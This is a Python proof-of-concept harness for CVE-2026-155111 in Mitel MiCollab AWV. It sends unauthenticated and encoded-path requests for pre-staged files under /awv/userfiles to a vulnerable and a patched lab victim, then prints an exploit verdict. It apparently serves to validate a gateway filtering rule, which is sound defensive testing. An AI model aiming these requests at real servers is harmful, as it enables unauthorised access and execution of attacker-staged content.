#!/usr/bin/env python3
r"""PoC harness for CVE-2026-155111 - Mitel MiCollab AWV serves pre-staged content anonymously.

What the exploit *is*, and how this harness knows
------------------------------------------------
NVD describes the vulnerability (MISA-2026-0015 family, KEV 2026-12-18, CVSS 8.1
`AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`, "exploited in the wild in December 2026") as an unauthenticated
attacker executing **pre-staged malicious content** because of an insecure web-server configuration.
Mitel publishes no PoC, no request sample and not even the directory or file name that holds the
staged content - the advisory, NVD and the aggregate mirrors all repeat the same sentence - so the
request set here is *declared* by the lane (see the store entry's banner) and read out of the entry the
way `lab/micollab-146879/poc.py` and `lab/micollab-146888/poc.py` read theirs:

    GET /awv/userfiles                    the staging folder itself (the directory listing)
    GET /awv/userfiles/default.aspx       the pre-staged file, with and without a credential
    GET /awv/userfiles/x.aspx             the pre-staged file, with and without a credential
    GET /awv/userfiles/x%2easpx           the same file's encoded spelling (friction-161's class)
    GET /awv/userfiles/notes.txt          a legitimate upload: the entry's accepted over-match
    GET /mca/, /awcuser/cgi-bin/vcs_call, /favicon.ico, /awv/userfilesx, /awv/user
                                          the entry's negatives (the boundary it does not claim)
    GET /awv/, /awcuser/, /nope, /        the victim's own surface, which the A/B needs as the
                                          requests a correct rule leaves proxied

`store_rows()` reads them from `app/routes.json`, which `build-vhost.py` generates from
`gen_store_entry.py` - the same table the store entry renders from and the table the container serves -
so a path added to the entry is probed in the next run and `bin/exploit-regress.py` cannot find a
claimed path that was never measured (`lab/apim-139934`'s harness records why that matters). The
entry's `tests.negative` values are probed as well, from the rendered entry rather than from a second
hand-kept list, so "the entry does not claim this" is measured too instead of only asserted.

The two victims come from one Containerfile (`provision.sh`); the only difference is
`anonymous_userfiles_read`, which is exactly what the fix changes.

What this script proves, and how
--------------------------------
`check` probes every declared request against one victim and prints one row per request: method,
target, status, byte count, body sha256 and an **answer class**. The class is what makes the evidence
readable, because "200" alone does not say who answered or what it proved:

    awv-staged(<path>)          200 with the staging folder's content - on this CVE a 200 with no
                                credential is the vulnerability's answer, and the body carries the
                                `content:`/`executed as:` lines the staged file prints
    awv-file(<path>)            200 with a staged file served verbatim (the legitimate upload the tier-1
                                rule also claims - the entry's declared over-match)
    awv-auth-failure            401 `Unauthorized: Access is denied due to invalid credentials` - the
                                *fix's* answer to an anonymous request for the same path
    awv-page(<name>)            200 on a page the app serves to everyone: what an unauthenticated caller
                                legitimately gets, so it never counts as the exploit
    http-404                    the origin's 404 document - the correct answer to the negatives
    app-redirect                the 302 to `/awv/` the victim answers at `/`
    gateway-inline(<v>)         the fleet-filter gateway answered from a deception profile, so the
                                victim never saw the request: the *other* half of the proof, never
                                counted as the exploit working
    other(<status>)             anything else

`exploit` prints that matrix and then the three-request sequence the CVE describes - a page the app
serves to anyone (the origin is alive), the staged file with **no** credential (the act), the same file
with the deployment's credential (proving the anonymous 200 was not an open endpoint but the missing
auth gate) - and prints the verdict. The exact string is a contract: `bin/exploit-regress.py` and
`lab/exploits/CVE-2026-155111/manifest.json` read it back out of the recorded session, so it is not a
log line (skill step 6).

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8178 --arm vuln    [--out FILE] [--json FILE]
    ./poc.py exploit --target http://10.20.0.226:8179 --arm patched [--out FILE]
    ./poc.py both    --vuln http://10.20.0.226:8178 --patched http://10.20.0.226:8171 \
                     --out probes/exploit-both.txt --json probes/measured.json
    ./poc.py check   --target http://127.0.0.1:8806 --arm with --host-header 10.20.0.226:8178

`--host-header` is what lets the same probe set run through the shared listener: the entry's paths are
vhost-relative, so pointing at the proxy needs the origin's authority in `Host` (the `lab/apim-139934`
and `lab/php-151113` harnesses do the same).

`both` is the mode that produces `probes/measured.json`: the store entry's `verify:` text quotes the
number of probes and both arms' verdicts, so the file has to be produced by a run that covered both
arms, and `gen_store_entry.py --check-sync` then refuses a store entry describing a different
measurement than the one on disk.
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import gen_store_entry as gse                                # noqa: E402  the entry and its routes

CVE = gse.CVE
MEASURED = os.path.join(HERE, "probes", "measured.json")

# What the app answers with, and how `classify()` tells "the staged content answered" from "the fix
# answered" from "a public page answered". The two marker lines are in the body because the staged
# script prints them (`content: <path>`, `executed as: $(id)`), which is what distinguishes the
# executed content from a generic 200 - the same trick lab/micollab-146888 uses with `tpclient:` and
# lab/barracuda-151754 with `cat: can't open`.
STAGED_BODY = re.compile(rb"\ncontent: (/awv/userfiles/\S*)\n")
IDENTITY_BODY = re.compile(rb"\nexecuted as: (\S+)\n")
AUTH_FAILED = re.compile(rb"<title>Unauthorized</title>")
PAGE_TITLE = re.compile(rb"<title>([^<]*)</title>")


# ------------------------------------------------------------------ the request set, from the entry
def store_rows():
    """[(method, request, headers, variant, group)] - every request the entry declares, plus the app's.

    `app/routes.json` is the artefact `build-vhost.py` generates from the generator and the same one
    the container serves, so the harness, the victim and the entry read one list (the
    `lab/iis-145705` correction: the store declared one tree and the running vhost served another).
    Headers come from the row rather than being rebuilt here, because the header *value* is half of what
    the entry declares (`lab/pingam-133146/poc.py`'s field-name lesson: reading the wrong field
    silently sent empty bodies and every POST answered 400).

    The entry's `tests.negative` paths are appended too - they are not routes the app declares (they are
    the paths it must refuse), so `routes.json` cannot carry them, and a harness that probes only the
    claimed paths measures half the entry (`lab/micollab-146888/poc.py`'s `NOT_SERVED` set, same reason).
    """
    routes = os.path.join(HERE, "app", "routes.json")
    rows = []
    if os.path.isfile(routes):
        with open(routes, encoding="utf-8") as handle:
            document = json.load(handle)
        if document.get("cve") != CVE:
            raise SystemExit("%s: routes.json is for %s, not %s - run build-vhost.py"
                             % (__file__, document.get("cve"), CVE))
        rows = [(row["method"], row["request"], dict(row.get("headers") or {}), row["variant"],
                 row["group"]) for row in document["routes"]]
    else:
        rows = [(method, request, dict(headers or {}), variant, group)
                for variant, group, method, request, headers in gse.variant_requests()]
    seen = {(row[0], row[1]) for row in rows}
    for variant in gse.entry_dict()["variants"]:
        for negative in variant["tests"].get("negative", []):
            if ("GET", negative) not in seen:
                seen.add(("GET", negative))
                rows.append(("GET", negative, {}, variant["name"], "not_served"))
    return rows


# ------------------------------------------------------------------------- one request, no surprises
def probe(target, path, method="GET", headers=None, host_header=None, source_address=None):
    """One HTTP request, no redirect following, and everything the evidence needs back as a dict.

    `http.client` and not `curl`: curl follows redirects - and this app's `/` answers 302, so a
    curl-based probe would record `/awv/`'s bytes for `/` and never show the redirect the arm spec
    records (the `lab/apps/apache.md` lesson about normalised request targets) - and curl would also
    re-encode a target like `/awv/userfiles/x%2easpx`, which this entry declares on purpose
    (friction-161: the gateway folds escapes rather than decoding them, so the encoded spelling is a
    different row and has to go out byte-for-byte).

    `source_address` is what `gw-ab.py` passes to give each probe its own client address. The gateway
    quarantines per *source* (`on_quarantined = "inline"`, `map_memo_ttl = 300`), so every probe from
    one address after the first is answered from the memo instead of by the rule under test - and
    `lab/apps/apache.md` records exactly that failure mode (a benign control from the same address as
    the exploit returns the quarantine profile and looks like a false positive).
    """
    scheme, _, rest = target.partition("://")
    authority = rest.split("/")[0]
    conn = (http.client.HTTPSConnection(authority, timeout=20, source_address=source_address)
            if scheme == "https"
            else http.client.HTTPConnection(authority, timeout=20, source_address=source_address))
    request_headers = {"User-Agent": "ff-lab-poc/1.0 (%s)" % CVE, "Accept": "text/html"}
    request_headers.update(headers or {})
    if host_header:
        request_headers["Host"] = host_header
    conn.request(method, path, headers=request_headers)
    response = conn.getresponse()
    data = response.read()
    response_headers = dict(response.getheaders())
    conn.close()
    return {"method": method, "request": path,
            "headers": dict(headers or {}),
            "status": response.status, "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
            "response_headers": response_headers,
            "body_text": data.decode("utf-8", "replace")}


def classify(result):
    """The answer class - who answered, and with what. See the module docstring."""
    headers, body, status = result["response_headers"], result["body_text"].encode("utf-8"), \
        result["status"]
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        # The header the gateway's own answers carry (`X-Fleet-Filter-Deception:
        # exploit-probe;drip_ms=...;chunks=...`); a request the gateway *proxied* carries neither,
        # which is what makes the two arms of the A/B distinguishable from a response alone.
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    if status == 302 and lowered.get("location") == "/awv/":
        return "app-redirect"
    if status == 200 and STAGED_BODY.search(body):
        return "awv-staged(%s)" % STAGED_BODY.search(body).group(1).decode("utf-8", "replace")
    if status == 401 and AUTH_FAILED.search(body):
        return "awv-auth-failure"
    if status == 200 and result["request"].startswith("/awv/userfiles/"):
        # A staged file served verbatim (no script, so no `content:` line): the entry still claims it at
        # tier 1 - a rule for a folder cannot tell the malicious upload from the conference notes - so
        # the class has to name it rather than fall through to `other(200)`.
        return "awv-file(%s)" % result["request"]
    if status == 200 and b"<title>" in body:
        title = PAGE_TITLE.search(body)
        name = title.group(1).decode("utf-8", "replace") if title else "?"
        # A staged file served verbatim (no script, no execution) is its own class, because the entry
        # claims it at tier 1 and the reader has to be able to tell it from content that executed.
        if name == "404 - Page not found" or "cannot be found" in name:
            return "http-404"
        return "awv-page(%s)" % name
    if status == 404:
        return "http-404"
    return "other(%d)" % status


def row_text(result):
    """One matrix line: `METHOD path  status bytes sha256  class` (the CVE-2026-87887 format)."""
    target = result["request"]
    if len(target) > 62:
        target = target[:40] + ".." + target[-20:]
    auth = "auth" if result["headers"].get("Authorization") else "anon"
    return "%-6s %-62s %3d %7dB  %s  %s [%s]" % (result["method"], target, result["status"],
                                                 result["bytes"], result["sha256"][:16],
                                                 classify(result), auth)


# ---------------------------------------------------------------------- the exploit sequence itself
EXPLOIT_BASELINE = "/awv/"                       # public: the app answers an unauthenticated caller
EXPLOIT_TARGET = "/awv/userfiles/x.aspx"         # the pre-staged content the missing gate exposes
EXPLOIT_CONTROL_AUTH = gse.basic(gse.DEPLOYMENT_USER, gse.DEPLOYMENT_PASSWORD)


def exploit_sequence(target, arm, host_header=None):
    """The three requests the CVE's abuse is, in order, with the answer each produced.

    1. `GET /awv/` with no credential - the page any caller gets, which proves the origin is alive and
       answering before any claim about its configuration is made;
    2. `GET /awv/userfiles/x.aspx` with **no** credential - the act itself: on the vulnerable arm the
       body is the pre-staged content, printed by the staged script as it runs (`content:`,
       `executed as: uid=500(www)`), which is NVD's "execute pre-staged malicious content ... in the
       context of the web server" measured rather than quoted;
    3. `GET /awv/userfiles/x.aspx` with the *deployment's* credential - the control inside the sequence:
       if the path answered 404 anonymously the run would prove a missing file rather than a missing
       authorisation check, and this request shows the very same object - same bytes on the vuln arm,
       same 200 - is served to an authenticated caller too. `lab/exploits/CVE-2026-87887` is the
       correction for a victim that answered everything the same way.

    Step 3 is also what makes the patched arm's verdict meaningful: on the fixed arm steps 1 and 3
    still answer 200 and only step 2 flips to 401, so "the fix stopped this request" and "the server is
    still the same server" are both in the same transcript.
    """
    steps = [("public-page", probe(target, EXPLOIT_BASELINE, "GET", None, host_header))]
    anonymous = probe(target, EXPLOIT_TARGET, "GET", None, host_header)
    steps.append(("staged-content-anonymous", anonymous))
    steps.append(("staged-content-authenticated",
                  probe(target, EXPLOIT_TARGET, "GET", {"Authorization": EXPLOIT_CONTROL_AUTH},
                        host_header)))
    return steps


def exploit_verdict(arm, steps):
    """EXPLOITED / NOT-VULNERABLE / CONTROL-ANSWERED / INCONCLUSIVE, plus the sentence saying why.

    `steps` is the `[(label, probe_result), ...]` list from `exploit_sequence()`.

    `--arm` is not trusted to decide the verdict: the answer decides it and the arm only names the
    file. A run against a victim that is not the arm it claims shows up here as a verdict that does not
    match the file name, which is the point (the rule `lab/php-151113`'s harness documents: the printed
    string is a contract, not a log line).
    """
    baseline, anonymous, authenticated = steps[0][1], steps[1][1], steps[2][1]
    kind = classify(anonymous)
    if kind.startswith("gateway-inline"):
        return "CONTROL-ANSWERED", ("the gateway answered the staged-content request from a deception "
                                    "profile (%s), so the victim never saw it - the exploit cannot be "
                                    "claimed from this run, and this is the half that proves the "
                                    "control stops it" % kind)
    if kind.startswith("awv-staged") or kind.startswith("awv-file"):
        identity = IDENTITY_BODY.search(anonymous["body_text"].encode("utf-8", "replace"))
        executed = (" and its body reports `%s`" % identity.group(1).decode("utf-8", "replace")
                    if identity else "")
        return "EXPLOITED", ("the pre-staged content came back for a request that carried no credential "
                             "(%d bytes, sha256 %s)%s, while the same path with this deployment's "
                             "credential answered %s (%d bytes, sha256 %s): the anonymous request is "
                             "what the fix removes, so on this arm the insecure default is present"
                             % (anonymous["bytes"], anonymous["sha256"][:16], executed,
                                classify(authenticated), authenticated["bytes"],
                                authenticated["sha256"][:16]))
    if kind == "awv-auth-failure":
        return "NOT-VULNERABLE", ("the server refused the anonymous request for the staged path with 401 "
                                  "`Unauthorized: Access is denied due to invalid credentials` (sha256 "
                                  "%s) while the public page still answered %d and the same path with "
                                  "the deployment's credential still answered %s (%d bytes): the "
                                  "insecure default is gone, which is the fixed behaviour"
                                  % (anonymous["sha256"][:16], baseline["status"],
                                     classify(authenticated), authenticated["bytes"]))
    return "INCONCLUSIVE", ("the staged request answered %s, which is neither staged content, an "
                            "authentication refusal, nor a gateway answer" % kind)


# ------------------------------------------------------------------------------------- the modes
def run_matrix(target, arm, host_header=None):
    rows = []
    for method, request, headers, variant, group in store_rows():
        result = probe(target, request, method, headers, host_header)
        result["variant"], result["group"] = variant, group
        result["arm"] = arm
        rows.append(result)
    return rows


def matrix_text(rows, target, arm, mode, extra_headers=()):
    """The transcript: one line per declared request, grouped by fixture class, plus the counts."""
    lines = ["%s %s against %s (arm: %s)%s" % (
        CVE, mode.upper(), target, arm,
        " [%s]" % "; ".join(extra_headers) if extra_headers else ""), ""]
    groups = [("staged_content", "the staging folder (what the tier-[1,2] rule claims)"),
              ("app_surface", "the vhost's own surface (the A/B's benign control)"),
              ("not_served", "negative fixtures (the entry must NOT claim these)")]
    for group, heading in groups:
        group_rows = [r for r in rows if r["group"] == group]
        if not group_rows:
            continue
        lines.append(heading)
        lines.extend("  %s [%s]" % (row_text(r), r["variant"]) for r in group_rows)
        lines.append("")
    counts = {}
    for row in rows:
        counts[classify(row)] = counts.get(classify(row), 0) + 1
    lines.append("answer classes: " + ", ".join("%s=%d" % kv for kv in sorted(counts.items())))
    return lines


def main(argv=None):
    """CLI: the matrix, the exploit sequence and a verdict, and the merged probe log."""
    parser = argparse.ArgumentParser(description="%s PoC harness" % CVE)
    parser.add_argument("mode", choices=("check", "exploit", "both"),
                        help="check = the matrix; exploit = the matrix plus the sequence and a verdict; "
                             "both = run the vuln and patched targets and write the merged probe log")
    parser.add_argument("--target", help="http://host:port of the victim (or a listener)")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "with", "without",
                                                           "control"),
                        help="which victim/arm this run is against; names the output and the verdict")
    parser.add_argument("--host-header", default=None, help="Host header when the target is a proxy")
    parser.add_argument("--vuln", help="(`both`) the vulnerable victim's URL")
    parser.add_argument("--patched", help="(`both`) the fixed victim's URL")
    parser.add_argument("--out", default=None, help="write the transcript here")
    parser.add_argument("--json", dest="json_out", default=MEASURED,
                        help="write the machine-readable probe log here (default probes/measured.json)")
    args = parser.parse_args(argv)

    started = datetime.datetime.now(datetime.timezone.utc).isoformat(timespec="seconds")

    if args.mode == "both":
        if not (args.vuln and args.patched):
            parser.error("`both` needs --vuln and --patched")
        targets = (("vuln", args.vuln), ("patched", args.patched))
    else:
        if not args.target:
            parser.error("`%s` needs --target" % args.mode)
        targets = ((args.arm, args.target),)

    all_rows, summaries, transcripts = [], {}, []
    for arm, target in targets:
        rows = run_matrix(target, arm, args.host_header)
        all_rows.extend(rows)
        steps = exploit_sequence(target, arm, args.host_header)
        verdict, why = exploit_verdict(arm, steps)
        extra = ["Host: %s" % args.host_header] if args.host_header else []
        lines = matrix_text(rows, target, arm, args.mode if args.mode != "both" else "exploit", extra)
        if args.mode in ("exploit", "both"):
            lines.append("exploit sequence (the three requests the missing gate exposes)")
            for label, step in steps:
                lines.append("  %-28s %s" % (label + ":", row_text(step)))
            lines.append("")
            lines.append("verdict: %s (%s)" % (verdict, why))
        summaries[arm] = "%s - %s" % (verdict, why)
        transcripts.append("\n".join(lines))

    text = ("\n\n".join(transcripts) if args.mode == "both" else transcripts[0])
    print(text)
    if args.out:
        os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
        with open(args.out, "w", encoding="utf-8") as handle:
            handle.write(text + "\n")
    if args.json_out:
        document = {"cve": CVE, "app": os.path.basename(HERE), "started": started,
                    "targets": {arm: target for arm, target in targets},
                    "verdicts": summaries,
                    "summary": {arm: summaries[arm] for arm, _t in targets},
                    "probes": [dict((k, v) for k, v in row.items() if k != "body_text")
                               | {"body_preview": row["body_text"][:400]} for row in all_rows]}
        os.makedirs(os.path.dirname(args.json_out) or ".", exist_ok=True)
        with open(args.json_out, "w", encoding="utf-8") as handle:
            json.dump(document, handle, indent=1, sort_keys=True)
            handle.write("\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
